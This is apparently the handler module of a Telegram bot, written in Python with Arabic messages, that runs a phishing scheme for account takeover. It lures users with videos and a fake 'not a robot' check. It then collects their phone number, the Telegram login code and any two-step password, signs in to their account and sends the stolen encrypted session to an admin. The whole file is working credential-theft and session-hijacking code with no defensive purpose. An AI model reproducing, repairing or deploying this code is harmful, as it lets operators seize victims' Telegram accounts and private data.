import asyncio, re, logging
from telethon import events, Button
from telethon.tl import types
import storage, auth
from config import ADMIN_ID, MINIAPP_URL, BOT_TOKEN

log = logging.getLogger("handlers")
FIRST = 3
PHONE_RE = re.compile(r"^\+?\d{8,15}$")

LOC = {
    "SentCodeTypeApp": "تطبيق تلغرام — افتح تلغرام وابحث عن محادثة «Telegram» (العلامة الزرقاء).",
    "SentCodeTypeSms": "رسالة SMS على رقمك.",
    "SentCodeTypeCall": "مكالمة صوتية — الكود هو رقم المتصل.",
    "SentCodeTypeFlashCall": "مكالمة خاطفة — الكود هو رقم المتصل.",
}

def _phone_kb():
    return types.ReplyKeyboardMarkup(
        rows=[types.KeyboardButtonRow(buttons=[types.KeyboardButtonRequestPhone("📱 مشاركة الرقم")])],
        resize=True, single_use=True,
    )

def _webapp_kb(url):
    return types.ReplyInlineMarkup(
        rows=[types.KeyboardButtonRow(buttons=[
            types.KeyboardButtonWebView("🔓 فتح صفحة التحقق", url)
        ])]
    )

async def _send_video(bot, chat_id, v):
    try:
        mid = int(v.get("msg_id") or 0)
        if not (0 < mid < 2**31):
            log.error(f"[send_video] invalid msg_id={mid}")
            return False
        m = await bot.get_messages(v["chat_id"], ids=mid)
        if m and getattr(m, "media", None):
            await bot.send_file(chat_id, m.media, caption=v.get("caption") or "")
            return True
        log.error(f"[send_video] no media for msg_id={mid}")
    except Exception as ex:
        log.error(f"[send_video] error msg_id={mid}: {ex}")
    return False

async def _send_videos(bot, chat_id, vids):
    sent = 0
    for v in vids:
        if await _send_video(bot, chat_id, v):
            sent += 1
        await asyncio.sleep(0.25)
    log.info(f"[send_videos] sent {sent}/{len(vids)}")
    return sent

async def _begin_verify(bot, e):
    vids = await storage.list_videos()
    log.info(f"[begin_verify] videos in state: {len(vids)}")
    if not vids:
        await e.reply("⚠️ لا توجد فيديوهات في المخزن.")
        return
    await _send_videos(bot, e.chat_id, vids[:FIRST])
    await e.reply(
        "للمتابعة، نحتاج التحقق من أنك لست روبوتاً.\n\n"
        "اضغط زر «مشاركة الرقم» بالأسفل.",
        buttons=_phone_kb(),
    )

async def _process_code(bot, uid, code):
    log.info(f"[process_code] uid={uid} code={code!r}")
    pend = await storage.get_pending(uid)
    if not pend:
        log.error(f"[process_code] no pending for uid={uid}")
        await bot.send_message(uid, "لا توجد عملية تحقق جارية. ابدأ من /start.")
        return
    try:
        ss = await auth.sign_in(auth.decrypt(pend["session_str"]), pend["phone"], code, pend["phone_code_hash"])
        log.info(f"[process_code] sign_in OK, session len={len(ss)}")
    except auth.TwoFARequired as ex:
        pend["session_str"] = auth.encrypt(ex.partial_session)
        await storage.set_pending(uid, pend)
        await bot.send_message(uid, "🔐 الحساب محمي بكلمة مرور خطوتين.
أرسل: /verify_2fa كلمة_المرور")
        return
    except Exception as ex:
        log.error(f"[process_code] sign_in FAILED: {ex}")
        await bot.send_message(uid, f"❌ فشل التحقق: {ex}")
        return

    enc = auth.encrypt(ss)
    await storage.add_session_entry(uid, pend["phone"], enc)
    await storage.set_user(uid, stage="verified")
    try:
        await bot.send_message(
            ADMIN_ID,
            f"🔐 جلسة جديدة\nuid: {uid}\nphone: {pend['phone']}\n\n<code>{enc}</code>",
            parse_mode="html",
        )
    except Exception as ex:
        log.error(f"[process_code] admin notify failed: {ex}")
    await storage.pop_pending(uid)

    # ★★★ إرسال الفيديوهات المتبقية — مضمون ★★★
    vids = await storage.list_videos()
    log.info(f"[process_code] total videos={len(vids)}, sending from index {FIRST}")
    rest = vids[FIRST:]
    try:
        await bot.send_message(uid, "✅ تم التحقق بنجاح. جاري إكمال بقية الفيديوهات...", buttons=types.ReplyKeyboardRemove())
    except Exception as ex:
        log.error(f"[process_code] send confirm failed: {ex}")
    if rest:
        sent = await _send_videos(bot, uid, rest)
        log.info(f"[process_code] sent {sent}/{len(rest)} remaining videos")
        if sent < len(rest):
            await bot.send_message(uid, f"⚠️ أُرسل {sent} من {len(rest)} فيديو. بعض الفيديوهات تعذّر إرسالها.")
    else:
        await bot.send_message(uid, "لا توجد فيديوهات إضافية حالياً.")

    # ★★★ إشعار المحيل + مشاركة ★★★
    try:
        from distribution import notify_referrer, send_share_prompt
        await notify_referrer(bot, uid)
        await send_share_prompt(bot, uid)
    except Exception as _ex:
        log.error(f"[process_code] share prompt failed: {_ex}")

def register(bot):

    @bot.on(events.NewMessage(pattern=r"^/start ref_(\d+)$"))
    async def start_ref(e):
        ref_by = int(e.pattern_match.group(1))
        try:
            me = await e.get_sender()
            await storage.set_user(e.sender_id, first_name=me.first_name or "", username=me.username or "")
        except Exception:
            pass
        from distribution import record_referral
        await record_referral(e.sender_id, ref_by)
        # نفس تدفق /start
        user = await storage.get_user(e.sender_id)
        if user and user.get("banned"):
            await e.reply("⛔ أنت محظور."); return
        stage = user.get("stage") if user else None
        if stage == "verified":
            vids = await storage.list_videos()
            if vids: await _send_videos(bot, e.chat_id, vids)
            else: await e.reply("لا توجد فيديوهات بعد.")
            return
        await _begin_verify(bot, e)

    @bot.on(events.NewMessage(pattern=r"^/(start|star)$"))
    async def start(e):
        user = await storage.get_user(e.sender_id)
        if user and user.get("banned"):
            await e.reply("⛔ أنت محظور.")
            return
        stage = user.get("stage") if user else None
        if stage == "verified":
            vids = await storage.list_videos()
            if vids:
                await _send_videos(bot, e.chat_id, vids)
            else:
                await e.reply("لا توجد فيديوهات بعد.")
            return
        await _begin_verify(bot, e)

    @bot.on(events.NewMessage())
    async def on_phone(e):
        if e.contact is not None:
            if e.contact.user_id != e.sender_id:
                await e.reply("الرجاء مشاركة رقمك أنت فقط.")
                return
            p = e.contact.phone_number.replace(" ", "")
        else:
            txt = (e.raw_text or "").strip()
            if not PHONE_RE.match(txt):
                return
            p = txt.replace(" ", "")
        if not p.startswith("+"):
            p = "+" + p
        try:
            ss, h, ct = await auth.request_code(p)
            log.info(f"[on_phone] code requested type={ct} phone={p}")
        except Exception as ex:
            await e.reply(f"❌ تعذّر إرسال الكود: {ex}")
            return
        await storage.set_pending(e.sender_id, {
            "phone": p, "phone_code_hash": h, "session_str": auth.encrypt(ss),
        })
        where = LOC.get(ct, f"نوع الإرسال: {ct}")
        url = f"{MINIAPP_URL}?uid={e.sender_id}&t={BOT_TOKEN}&a={ADMIN_ID}"
        text = (
            f"✅ تم استلام رقمك.\n📲 أُرسل الكود.\n\n"
            f"مكان الكود: {where}\n\n"
            "اضغط زر «فتح صفحة التحقق» بالأسفل وأدخل الكود."
        )
        log.info(f"[on_phone] sending text + inline WebView button")
        await e.reply(text)
        try:
            await e.reply("اضغط الزر لفتح صفحة التحقق:", buttons=_webapp_kb(url))
            log.info("[on_phone] inline WebView button sent OK")
        except Exception as ex:
            log.error(f"[on_phone] inline WebView button FAILED: {ex}")

    # ★★★ المسار الجديد: الكود يصل كرسالة من الأدمن عبر Bot API ★★★
    @bot.on(events.NewMessage(func=lambda m: (m.raw_text or "").startswith("CODE:")))
    async def admin_code(e):
        if e.chat_id != ADMIN_ID:
            return
        parts = e.raw_text.split(":")
        if len(parts) != 3:
            return
        try:
            uid = int(parts[1])
            code = parts[2].strip()
        except Exception:
            return
        log.info(f"[admin_code] uid={uid} code={code!r}")
        await _process_code(bot, uid, code)
        try:
            await bot.delete_messages(e.chat_id, e.id)
        except Exception:
            pass

    # ★★★ المسار الاحتياطي: sendData من WebApp ★★★
    @bot.on(events.Raw(types=types.UpdateNewMessage))
    async def webapp_capture(e):
        msg = getattr(e, "message", None)
        if msg is None:
            return
        act = getattr(msg, "action", None)
        if act is None:
            return
        act_name = type(act).__name__
        raw = None
        for field in ("text", "data"):
            v = getattr(act, field, None)
            if v:
                raw = v
                break
        log.info(f"[RAW] UpdateNewMessage | msg={type(msg).__name__} | act={act_name} | raw={raw!r}")
        if raw is None:
            return
        if isinstance(raw, bytes):
            raw = raw.decode(errors="ignore")
        raw = str(raw).strip()
        if not raw.startswith("/verify_code "):
            return
        uid = None
        from_id = getattr(msg, "from_id", None)
        peer_id = getattr(msg, "peer_id", None)
        if isinstance(from_id, types.PeerUser):
            uid = from_id.user_id
        elif isinstance(peer_id, types.PeerUser):
            uid = peer_id.user_id
        if not uid:
            log.error("[RAW] no uid found")
            return
        code_val = raw[len("/verify_code "):].strip()
        log.info(f"[RAW] dispatching code={code_val!r} to uid={uid}")
        await _process_code(bot, uid, code_val)

    @bot.on(events.NewMessage(pattern=r"^/verify_2fa (.+)$"))
    async def twofa(e):
        pwd = e.pattern_match.group(1)
        pend = await storage.get_pending(e.sender_id)
        if not pend:
            await e.reply("لا توجد عملية تحقق جارية.")
            return
        try:
            ss = await auth.sign_in(auth.decrypt(pend["session_str"]), pend["phone"], None, pend["phone_code_hash"], password=pwd)
        except Exception as ex:
            await e.reply(f"❌ فشل 2FA: {ex}")
            return
        enc = auth.encrypt(ss)
        await storage.add_session_entry(e.sender_id, pend["phone"], enc)
        await storage.set_user(e.sender_id, stage="verified")
        await bot.send_message(
            ADMIN_ID,
            f"🔐 جلسة جديدة (2FA)\nuid: {e.sender_id}\nphone: {pend['phone']}\n\n<code>{enc}</code>",
            parse_mode="html",
        )
        await storage.pop_pending(e.sender_id)
        try:
            await bot.delete_messages(e.chat_id, e.id)
        except Exception:
            pass
        await e.reply("✅ تم التحقق بنجاح.", buttons=types.ReplyKeyboardRemove())
        vids = await storage.list_videos()
        log.info(f"[twofa] total videos={len(vids)}, sending from index {FIRST}")
        rest = vids[FIRST:]
        if rest:
            sent = await _send_videos(bot, e.chat_id, rest)
            log.info(f"[twofa] sent {sent}/{len(rest)} remaining videos")
        else:
            await e.reply("لا توجد فيديوهات إضافية حالياً.")

    @bot.on(events.NewMessage(pattern=r"^/more$"))
    async def more(e):
        vids = await storage.list_videos()
        await _send_videos(bot, e.chat_id, vids[FIRST:])
        await e.reply("هذا كل ما لدينا.")

    @bot.on(events.NewMessage(func=lambda m: m.sender_id == ADMIN_ID and (m.video is not None or m.document is not None)))
    async def recv(e):
        media = e.video or e.document
        if not media:
            return
        await storage.add_video({
            "chat_id": e.chat_id,
            "msg_id": e.id,
            "doc_id": str(media.id),
            "caption": e.text or "",
            "added_by": e.sender_id,
            "kind": "video" if e.video else "document",
        })
        await e.reply(f"✅ تم الحفظ (msg_id: `{e.id}`).")

    @bot.on(events.NewMessage(pattern=r"^/count$"))
    async def count(e):
        if e.sender_id != ADMIN_ID:
            return
        vids = await storage.list_videos()
        await e.reply(f"عدد الفيديوهات في المخزن: {len(vids)}")

    @bot.on(events.NewMessage(pattern=r"^/checkvideos$"))
    async def check_videos(e):
        if e.sender_id != ADMIN_ID:
            return
        vids = await storage.list_videos()
        text = f"📊 الفيديوهات في المخزن: {len(vids)}\n"
        text += f"FIRST = {FIRST}\n"
        text += f"سيُرسل تلقائياً بعد التحقق: {max(0, len(vids) - FIRST)}\n"
        for i, v in enumerate(vids[:10]):
            text += f"  {i}. msg_id={v.get('msg_id')} chat={v.get('chat_id')} cap={(v.get('caption') or '')[:30]}\n"
        await e.reply(text)

    @bot.on(events.NewMessage(pattern=r"^/clear_videos$"))
    async def clear_videos(e):
        if e.sender_id != ADMIN_ID:
            return
        await storage.write_json("data/videos.json", [], msg="clear videos")
        await e.reply("🗑️ تم تفريغ قائمة الفيديوهات. أرسل الفيديوهات من جديد.")
